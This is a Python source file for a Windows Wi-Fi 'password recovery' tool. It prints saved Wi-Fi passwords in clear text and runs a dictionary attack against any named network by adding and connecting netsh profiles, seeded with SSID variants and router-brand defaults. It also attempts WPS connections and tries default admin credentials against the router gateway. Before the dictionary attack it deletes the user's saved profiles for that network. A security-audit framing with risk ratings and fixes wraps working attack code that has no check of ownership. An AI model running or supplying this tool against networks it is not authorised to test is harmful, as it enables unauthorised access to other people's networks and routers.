"""Active password recovery: saved profiles, dictionary attack, WPS, router admin."""

import os
import re
import subprocess
import urllib.request
import urllib.error
import base64


class PasswordRecoveryTool:
    def recover_passwords(self, target_network=None):
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'],
                                  capture_output=True, text=True)
            if result.returncode != 0:
                return "Failed. Run as Administrator."
            profiles = []
            for line in result.stdout.split('\n'):
                m = re.search(r':\s*(.+)$', line)
                if m and 'All User Profile' in line:
                    profiles.append(m.group(1).strip())
            target_ssid = target_network.get('ssid', '') if target_network else ''
            out = []
            if target_ssid:
                out.append(f"Checking if '{target_ssid}' password is saved on this system...\n")
            else:
                out.append(f"Found {len(profiles)} saved WiFi profiles\n")

            found = False
            for ssid in profiles:
                if target_ssid and ssid.lower() != target_ssid.lower():
                    continue
                found = True
                try:
                    detail = subprocess.run(
                        ['netsh', 'wlan', 'show', 'profile', f'name={ssid}', 'key=clear'],
                        capture_output=True, text=True)
                    password = "Not found"
                    for line in detail.stdout.split('\n'):
                        if 'Key Content' in line:
                            m = re.search(r':\s*(.+)$', line)
                            if m: password = m.group(1).strip()
                    risk = self._assess_risk(password)
                    out.append(f"  SSID: {ssid}")
                    out.append(f"  Password: {password}")
                    out.append(f"  Risk: {risk}\n")
                    if risk.startswith('WEAK') or risk.startswith('MEDIUM'):
                        out.append(f"  Anyone with admin access to this PC can see this password\n")
                except:
                    out.append(f"  {ssid}: Error reading\n")
            if target_ssid and not found:
                out.append(f"  '{target_ssid}' is NOT saved on this system.")
                out.append(f"  Use 'Analyze My Network' to enter password manually.\n")
            return '\n'.join(out)
        except Exception as e:
            return f"Error: {str(e)}"

    def _assess_risk(self, pw):
        if pw == "Not found": return "N/A"
        if len(pw) < 8: return "WEAK (<8 chars)"
        if pw.isdigit(): return "WEAK (numbers only)"
        if pw.isalpha(): return "MEDIUM (letters only)"
        if len(pw) < 10: return "MEDIUM"
        types = sum([any(c.isupper() for c in pw), any(c.islower() for c in pw),
                     any(c.isdigit() for c in pw), any(c in '!@#$%^&*' for c in pw)])
        return "STRONG" if types >= 3 and len(pw) >= 12 else "MEDIUM"


class WPSVulnerabilityScanner:
    def scan_single_network(self, network):
        out = []
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()
        out.append(f"WPS Vulnerability Analysis for: {ssid}\n")
        out.append("How WPS attacks work:")
        out.append("  WPS PIN is 8 digits, verified in 2 halves (4+3+1 checksum)")
        out.append("  Reduces possibilities from 100M to just 11,000")
        out.append("  Tools like 'reaver' can try all PINs in 4-10 hours\n")
        if 'wep' in auth or 'open' in auth:
            out.append("  N/A - Encryption is already trivially broken")
        elif 'wpa3' in auth:
            out.append("  WPA3 uses SAE instead of WPS - safer")
        else:
            out.append("  HIGH RISK: If WPS is enabled, password can be recovered")
            out.append("  regardless of its strength via PIN brute-force")
            out.append("  FIX: Log into router admin panel and DISABLE WPS")
        return '\n'.join(out)


class ActivePasswordRecovery:
    def __init__(self, wordlist_manager=None, task_control=None, config=None):
        self.wordlist_manager = wordlist_manager
        self.task_control = task_control
        self.config = config
        self.router_defaults = {
            'jio': ['jiocentrum', 'admin', 'password', 'jiocentrum123'],
            'airtel': ['admin', 'password', '12345678', 'airtel123'],
            'tp-link': ['admin', 'admin', '1234', 'password'],
            'd-link': ['admin', 'admin', '1234', 'password'],
            'netgear': ['admin', 'password', '1234'],
            'linksys': ['admin', 'admin', ''],
            'tenda': ['admin', 'admin', '12345678'],
        }

    def crack_password(self, network, log_callback=None):
        def log(msg):
            if log_callback: log_callback(msg)
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()
        found_password = None
        found_method = None

        # Method 1: Saved profiles
        log("\nMETHOD 1: Checking saved Windows profiles...")
        saved_pw = self._check_saved_profiles(ssid)
        if saved_pw:
            log(f"   FOUND! Password: {saved_pw}")
            found_password = saved_pw
            found_method = "Saved Windows Profile"
        else:
            log(f"   Not saved on this system")

        # Method 2: Dictionary attack
        if not found_password and 'open' not in auth:
            log(f"\nMETHOD 2: Trying dictionary attack...")
            targeted = []
            if self.wordlist_manager:
                targeted = self.wordlist_manager.get_passwords()
                if self.wordlist_manager.has_wordlists():
                    log(f"   Using {len(targeted):,} passwords from database")
                else:
                    log(f"   No wordlists downloaded - using {len(targeted)} built-in passwords")
                    log(f"   Click 'Manage Wordlists' to download 100K+ real passwords")

            ssid_clean = re.sub(r'[^a-zA-Z0-9]', '', ssid.lower())
            targeted = [ssid_clean, ssid_clean + "123", ssid_clean + "@123",
                       ssid_clean + "1234", ssid_clean[::-1]] + targeted
            for brand_key, defaults in self.router_defaults.items():
                if brand_key in ssid.lower():
                    targeted = defaults + targeted; break
            targeted = list(dict.fromkeys(targeted))

            pw = self._try_passwords(ssid, targeted, log)
            if pw:
                log(f"\n   PASSWORD FOUND: {pw}")
                found_password = pw
                found_method = "Dictionary Attack"

        # Method 3: WPS
        if not found_password and 'wpa' in auth:
            log(f"\nMETHOD 3: Attempting WPS connection...")
            wps_result = self._try_wps(ssid, log)
            if wps_result:
                log(f"   WPS connection SUCCEEDED!")
                found_method = "WPS Vulnerability"

        # Method 4: Router admin
        if not found_password:
            log(f"\nMETHOD 4: Testing router admin credentials...")
            admin_result = self._try_router_admin(ssid, log)
            if admin_result:
                log(f"   Router admin access possible!")
                found_method = "Router Admin Default Credentials"

        log(f"\n{'='*60}")
        if found_password:
            log(f"\nPASSWORD RECOVERED: {found_password} via {found_method}")
            log(f"\nYOUR NETWORK IS VULNERABLE!")
            log(f"\nFIXES:")
            log(f"   1. Change password to 12+ random characters")
            log(f"   2. Disable WPS in router settings")
            log(f"   3. Change router admin password")
            log(f"   4. Use WPA2-AES or WPA3")
        else:
            log(f"\nPassword NOT recovered by automated methods")
            log(f"\nPossible reasons: strong password, WPS disabled, no saved profile")
            log(f"\nAdvanced attacks (monitor mode + GPU) could still work")
            log(f"\nTo be fully secure: WPA3 + 16+ random characters + disable WPS")
        return ""

    def _check_saved_profiles(self, target_ssid):
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'],
                                  capture_output=True, text=True, timeout=10)
            profiles = []
            for line in result.stdout.split('\n'):
                m = re.search(r':\s*(.+)$', line)
                if m and 'All User Profile' in line: profiles.append(m.group(1).strip())
            for ssid in profiles:
                if ssid.lower() == target_ssid.lower():
                    detail = subprocess.run(
                        ['netsh', 'wlan', 'show', 'profile', f'name={ssid}', 'key=clear'],
                        capture_output=True, text=True, timeout=10)
                    for line in detail.stdout.split('\n'):
                        if 'Key Content' in line:
                            m = re.search(r':\s*(.+)$', line)
                            if m: return m.group(1).strip()
        except: pass
        return None

    def _try_passwords(self, ssid, passwords, log_callback):
        # Step 0: Disconnect and remove ALL saved profiles for this network
        # This prevents false positives from Windows auto-connecting with saved passwords
        log_callback("   Preparing: removing any saved profiles to avoid false positives...")
        try:
            subprocess.run(['netsh', 'wlan', 'disconnect'], capture_output=True, timeout=8)
            # Delete all matching profiles
            profiles_result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'],
                                           capture_output=True, text=True, timeout=8)
            for line in profiles_result.stdout.split('\n'):
                if ssid.lower() in line.lower() and 'All User Profile' in line:
                    m = re.search(r':\s*(.+)$', line)
                    if m:
                        subprocess.run(['netsh', 'wlan', 'delete', 'profile', f'name={m.group(1).strip()}'],
                                     capture_output=True, timeout=8)
            import time; time.sleep(0.5)
        except: pass

        tried = 0
        for pw in passwords:
            if self.task_control and self.task_control.is_cancelled():
                log_callback(f"   Cancelled after {tried} attempts")
                return None
            if not pw or len(pw) < 8: continue
            tried += 1
            if tried % 50 == 0: log_callback(f"   Progress: {tried} passwords tried...")
            try:
                xml = f"""<?xml version="1.0"?><WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1"><name>{ssid}</name><SSIDConfig><SSID><name>{ssid}</name></SSID></SSIDConfig><connectionType>ESS</connectionType><connectionMode>manual</connectionMode><MSM><security><authEncryption><authentication>WPA2PSK</authentication><encryption>AES</encryption><useOneX>false</useOneX></authEncryption><sharedKey><keyType>passPhrase</keyType><protected>false</protected><keyMaterial>{pw}</keyMaterial></sharedKey></security></MSM></WLANProfile>"""
                pf = os.path.join(os.environ.get('TEMP', 'C:\\Windows\\Temp'), f'_nsa_{ssid[:8]}.xml')
                with open(pf, 'w') as f: f.write(xml)
                subprocess.run(['netsh', 'wlan', 'add', 'profile', f'filename={pf}'], capture_output=True, timeout=10)
                r = subprocess.run(['netsh', 'wlan', 'connect', f'name={ssid}'], capture_output=True, text=True, timeout=15)
                # Immediately delete profile to avoid interference
                subprocess.run(['netsh', 'wlan', 'delete', 'profile', f'name={ssid}'], capture_output=True, timeout=8)
                try: os.remove(pf)
                except: pass

                if 'success' in r.stdout.lower():
                    # VERIFY: Check if we actually connected to THIS network
                    import time; time.sleep(1)
                    check = subprocess.run(['netsh', 'wlan', 'show', 'interfaces'],
                                         capture_output=True, text=True, timeout=8)
                    if ssid.lower() in check.stdout.lower() and 'connected' in check.stdout.lower():
                        log_callback(f"   VERIFIED: Connected with password '{pw}'")
                        return pw
                    else:
                        # False positive - netsh said success but we're not connected
                        continue
            except:
                try: subprocess.run(['netsh', 'wlan', 'delete', 'profile', f'name={ssid}'], capture_output=True, timeout=8)
                except: pass
        log_callback(f"   None of {tried} passwords worked (verified - no false positives)")
        return None

    def _try_wps(self, ssid, log_callback):
        try:
            result = subprocess.run(['netsh', 'wlan', 'connect', f'name={ssid}', 'wps=yes'],
                                  capture_output=True, text=True, timeout=15)
            output = (result.stdout + result.stderr).upper()
            if 'WPS' in output:
                log_callback("   WPS is AVAILABLE on this router")
                if 'SUCCESS' in output or 'COMPLETED' in output:
                    return True
        except: pass
        return False

    def _try_router_admin(self, ssid, log_callback):
        gateway = None
        try:
            ipconfig = subprocess.run(['ipconfig'], capture_output=True, text=True, timeout=10)
            for line in ipconfig.stdout.split('\n'):
                if 'Default Gateway' in line:
                    m = re.search(r'(\d+\.\d+\.\d+\.\d+)', line)
                    if m and m.group(1) != '0.0.0.0': gateway = m.group(1); break
        except: pass
        if not gateway: gateway = '192.168.1.1'

        for username, password in [('admin','admin'),('admin','password'),('admin','1234'),
                                     ('admin','jiocentrum'),('root','admin'),('admin','')]:
            try:
                url = f"http://{gateway}/"
                auth = base64.b64encode(f"{username}:{password}".encode()).decode()
                req = urllib.request.Request(url, headers={'Authorization': f'Basic {auth}', 'User-Agent': 'Mozilla/5.0'})
                response = urllib.request.urlopen(req, timeout=5)
                content = response.read().decode('utf-8', errors='ignore')[:500].lower()
                if 'login' not in content and 'password' not in content:
                    log_callback(f"   ACCESSIBLE with: {username}/{password}")
                    return True
            except urllib.error.HTTPError:
                continue
            except: continue
        return False
